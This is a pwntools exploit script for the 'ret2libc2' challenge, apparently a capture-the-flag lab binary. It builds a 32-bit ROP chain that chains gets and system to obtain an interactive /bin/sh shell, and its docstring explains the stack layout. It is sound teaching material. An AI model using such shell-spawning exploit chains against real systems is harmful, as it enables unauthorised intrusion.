#!/usr/bin/env python3
"""ret2libc2 -- synthesise ``/bin/sh`` with ``gets`` and call ``system`` on it.

``system@plt`` is available but no ``/bin/sh`` string exists anywhere in the
binary.  The ROP chain therefore runs two calls in sequence:

    main ret --> gets@plt  (writes "/bin/sh" into .bss buf2)
                 |
                 +--> system@plt(buf2)

Stack layout (each cell is 4 bytes), remembering that a function reached via
``ret`` sees ``[esp]`` as its *return address* and ``[esp+4]`` as its first
argument:

    [gets@plt] [system@plt] [buf2] [buf2]
                ^            ^      ^
                |            |      +-- system's argument (same buf2)
                |            +-- gets' argument: "/bin/sh" is written here
                +-- gets' return address

``gets`` consumes one stack cell on return, so ``system`` then sees the same
``buf2`` as both its (unused) return address and its argument.

The second input line (after the exploit line) becomes the contents of buf2.
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import flat, p32  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2libc2"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)

#: what the second ``gets`` should write into buf2
STAGE2 = b"/bin/sh\x00"


def build_stage1() -> bytes:
    return flat(
        b"A" * T["offset"],
        p32(T["gets_plt"]), p32(T["system_plt"]), p32(T["buf2"]), p32(T["buf2"]),
    )


def build_payload() -> bytes:
    """The single-line payload (stage 1); stage 2 is sent separately."""
    return build_stage1()


def exploit(io) -> None:
    io.sendline(build_stage1())
    io.sendline(STAGE2)
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    targets.assert_target(NAME, elf)
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, build_stage1())
        return 0
    exploit(pwnkit.start(BIN, args))
    return 0


if __name__ == "__main__":
    sys.exit(main())
